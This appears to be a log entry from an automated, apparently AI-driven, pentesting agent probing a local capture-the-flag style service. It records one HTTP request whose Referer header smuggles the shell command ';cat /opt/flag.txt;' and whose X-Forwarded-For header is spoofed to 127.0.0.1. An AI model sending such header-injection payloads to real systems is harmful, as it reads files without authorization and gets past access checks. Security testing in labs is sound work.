# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 301/200, compare response to baseline","directly_call_identifier":"header_injection_referer_cmd","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"User-Agent: Mozilla/5.0\nReferer: ;cat /opt/flag.txt;\nX-Forwarded-For: 127.0.0.1\nCookie: test=1","method":"GET","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32905/"}}
```

